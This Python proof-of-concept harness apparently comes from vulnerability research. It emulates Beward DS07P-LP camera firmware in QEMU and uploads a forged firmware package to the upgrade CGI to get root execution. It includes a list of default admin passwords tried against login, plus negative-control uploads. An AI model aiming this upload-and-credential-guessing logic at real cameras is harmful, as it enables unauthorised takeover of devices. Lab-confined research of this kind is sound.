#!/usr/bin/env python3
"""Boot the unmodified Beward DS07P-LP 3.1.0.0.4.27 program set in qemu-system-arm (full-system
emulation, level 1) and drive the upgrade CGI of the live vendor ix3000 daemon.

    python3 run_poc.py --initrd guest.cpio --out <rundir> --poc poc.udx --bad poc_bad_len.udx
                       --bad-magic poc_bad_magic.udx --user admin --pwd <password> --cmds guest_cmds.txt

Scenario (every request and raw response is logged verbatim to <rundir>/probes.txt; the guest
console, with everything the vendor program prints, goes to <rundir>/console.log):
  1. wait until the guest reports the vendor web server listening (`=== LAB: HTTP window ===`)
  2. GET /                          unauthenticated (HTTP 401 + Digest challenge)
  3. POST the PoC package to /cgi-bin/upgrade_cgi WITHOUT any credential   (expected: 401)
  4. (optional, --pre-cmds) inspect the emulated device through the lab operator shell
  5. authenticate as Administrator with HTTP Digest (or, without --pwd, try the first candidates
     of DEFAULT_PWDS until one is accepted)
  6. POST packages whose declared length / header magic is wrong   (negative controls)
  7. POST the forged PoC package                  (accepted: run_once.sh record executed as root)
  8. inspect the guest through the operator shell, then power off

The QEMU process is always terminated on exit; the guest can only be reached through 127.0.0.1
(slirp restrict=on) and cannot reach anything outside.
"""
import argparse
import json
import os
import pathlib
import re
import signal
import sys
import time

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))
import vmlib  # noqa: E402

DEFAULT_PWDS = ['admin', '12345', '123456', 'password', 'beward', 'root', '666666', '888888', '9999',
                'meinsm', 'admin123', '1234', '111111', '000000', 'pass', 'test', 'system', 'administrator']


def rand8():
    return '%08x' % int.from_bytes(os.urandom(4), 'big')


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--initrd', required=True, type=pathlib.Path)
    ap.add_argument('--out', required=True, type=pathlib.Path)
    ap.add_argument('--poc', type=pathlib.Path)
    ap.add_argument('--bad', type=pathlib.Path, help='package with a wrong declared length (negative control)')
    ap.add_argument('--bad-magic', type=pathlib.Path, help='package with a wrong header magic (negative control)')
    ap.add_argument('--user', default='admin')
    ap.add_argument('--pwd', help='Administrator password (default: try DEFAULT_PWDS[:--max-tries])')
    ap.add_argument('--max-tries', type=int, default=2, help='password candidates tried per run (brute-force lockout)')
    ap.add_argument('--pre-cmds', type=pathlib.Path, help='guest shell commands run before the login (one per line)')
    ap.add_argument('--cmds', type=pathlib.Path, help='guest shell commands run after the upload (one per line)')
    ap.add_argument('--no-poc', action='store_true')
    ap.add_argument('--no-poweroff', action='store_true', help='debug: leave QEMU running (caller must kill it)')
    ap.add_argument('--boot-timeout', type=int, default=300)
    a = ap.parse_args()
    a.out.mkdir(parents=True, exist_ok=True)
    for stale in ('probes.txt', 'console.log', 'qemu.log', 'summary.json', 'vm.json', 'vm.pid'):
        if (a.out / stale).exists():
            (a.out / stale).unlink()
    log = vmlib.Log(a.out / 'probes.txt')
    summary = {'steps': [], 'http_window_after_s': None}
    auth = vmlib.DigestAuth(a.user, a.pwd)

    def step(name, **kv):
        kv['step'] = name
        kv['t'] = round(time.monotonic() - vm.start, 1)
        summary['steps'].append(kv)

    def guest_cmds(path, section):
        for line in path.read_text().splitlines():
            if line.strip() and not line.startswith('#'):
                rc, outp = guest.cmd(line)
                log('\n### %s | guest command: %s\n%s--- rc=%s' % (section, line, outp, rc))

    def call(title, method, uri, path=None, use_auth=True, record=True):
        """One logged HTTP exchange.  use_auth=False sends no Authorization header (unauthenticated)."""
        if use_auth and auth.challenge is None:
            resp, _ = vmlib.http(vm.port, 'GET', '/', retries=12)
            auth.learn(resp)
        body = ctype = None
        note = ''
        if path is not None:
            data = path.read_bytes()
            body, ctype = vmlib.multipart(path.name, path.name, data)
            note = '$ uploaded %s: %d bytes, sha256 %s' % (path.name, len(data), vmlib.sha256(data))
        for attempt in (1, 2):
            hdr = auth.header(method, uri) if use_auth else None
            raw = vmlib.request(method, uri, body or b'', ctype, authorization=hdr)
            kw = dict(body=body, ctype=ctype, authorization=hdr) if path is not None else dict(authorization=hdr)
            resp, tries = vmlib.http(vm.port, method, uri, retries=12, **kw)
            if resp and vmlib.status_of(resp) == 401 and use_auth and attempt == 1 and auth.learn(resp):
                continue                      # nonce expired: retry once with the fresh challenge
            break
        if tries > 1:
            note += ('\n' if note else '') + '$ (%d attempts: ix3000 resets the connection(s) before its request loop is ready)' % tries
        if record:
            log.step(title, raw, resp, extra=note)
        return resp

    def upload(title, pkg, use_auth=True):
        resp = call(title, 'POST', '/cgi-bin/upgrade_cgi?&' + rand8(), pkg, use_auth)
        return {'http_status': vmlib.status_of(resp), 'response': vmlib.render(resp)[:300] if resp else None,
                'package': pkg.name, 'package_bytes': pkg.stat().st_size, 'package_sha256': vmlib.sha256(pkg.read_bytes())}

    for sig in (signal.SIGTERM, signal.SIGHUP, signal.SIGINT):
        signal.signal(sig, lambda s, f: sys.exit(128 + s))
    vm = vmlib.Vm(a.out, a.initrd).launch()
    guest = None
    try:
        t = vm.wait_console('=== LAB: HTTP window ===', a.boot_timeout)
        summary['http_window_after_s'] = t
        log('=== boot: qemu pid=%d, hostfwd 127.0.0.1:%d -> %s:80, HTTP window after %s s ===' % (vm.p.pid, vm.port, vmlib.GUEST_IP, t))
        if t is None:
            log('=== boot FAILED: HTTP window not reached ===')
            raise SystemExit(3)
        time.sleep(3)
        resp = call('unauthenticated GET /', 'GET', '/', use_auth=False)
        head = vmlib.split(resp)[0] if resp else ''
        step('get_root', http_status=vmlib.status_of(resp), bytes=len(resp or b''),
             server=(re.search(r'(?im)^server:\s*(.+)$', head) or [None, None])[1].strip() if resp else None,
             digest_challenge=bool(vmlib.challenge_of(resp)))
        auth.learn(resp)
        guest = vmlib.Guest(vm)
        if a.pre_cmds:
            guest_cmds(a.pre_cmds, 'before login')
        if a.no_poc:
            raise SystemExit(0)
        r = upload('PoC package uploaded WITHOUT any credential (no Authorization header)', a.poc, use_auth=False)
        step('upload_without_credentials', **r)
        if a.pwd is None:                     # --- factory-default Administrator password
            for cand in DEFAULT_PWDS[:a.max_tries]:
                auth.password = cand
                resp = call('credential check: Digest %s / %r  -> GET /' % (a.user, cand), 'GET', '/')
                if vmlib.status_of(resp) != 401:
                    step('login', user=a.user, password=cand, http_status=vmlib.status_of(resp), tried=DEFAULT_PWDS.index(cand) + 1)
                    break
            else:
                step('login', user=a.user, password=None, tried=a.max_tries)
                auth.password = None
        else:
            resp = call('login: Digest %s / %r  -> GET /' % (a.user, a.pwd), 'GET', '/')
            step('login', user=a.user, password=a.pwd, http_status=vmlib.status_of(resp))
            if vmlib.status_of(resp) == 401:
                auth.password = None
        if auth.password and a.poc:
            for label, pkg in (('bad_length', a.bad), ('bad_magic', a.bad_magic)):
                if pkg:
                    step('upload_' + label, **upload('negative control %s: %s, Administrator (Digest)' % (label, pkg.name), pkg))
                    time.sleep(4)
            step('upload_poc', **upload('PoC: attacker-forged .udx (records: /tmp/b09_22_written_by_udx, run_once.sh), '
                                        'Administrator (Digest %s)' % a.user, a.poc))
            time.sleep(8)
        if a.cmds:
            guest_cmds(a.cmds, 'after upload')
        # the vendor program prints its log on the guest console; keep the update-related lines
        vendor = [(i, l) for i, l in vm.vendor_lines()
                  if any(k in l for k in ('SS_NETMAIN_Update', 'SS_NETMAIN_WriteFile', 'UPDATE', 'upgrade', 'B09-22 POC', 'Upgrade',
                                          'ilename', 'invalid header', 'length not match', 'Request:', 'Bruteforce'))]
        text = '\n'.join(l for _i, l in vendor)
        keys = [k for k in ('SS_NETMAIN_UpdateFile', 'file length not match', 'invalid header flags', 'B09-22 POC MARKER',
                            'Uid:', 'run_once.sh') if k in text]
        step('vendor_log_keys', found=keys)
        log('\n### console.log lines printed by the vendor ix3000 (update path):\n' + '\n'.join(
            'console.log:%d: %s' % (i, l) for i, l in vendor))
    finally:
        if not a.no_poweroff:
            if guest is not None and vm.alive():
                guest.cmd('poweroff -f', timeout=8)
                try:
                    vm.p.wait(timeout=30)
                except Exception:
                    pass
            vm.close()
            summary['qemu_powered_down'] = 'reboot: Power down' in vm.console_text()
        (a.out / 'summary.json').write_text(json.dumps(summary, indent=2) + '\n')
    print(json.dumps(summary, indent=2))


if __name__ == '__main__':
    main()
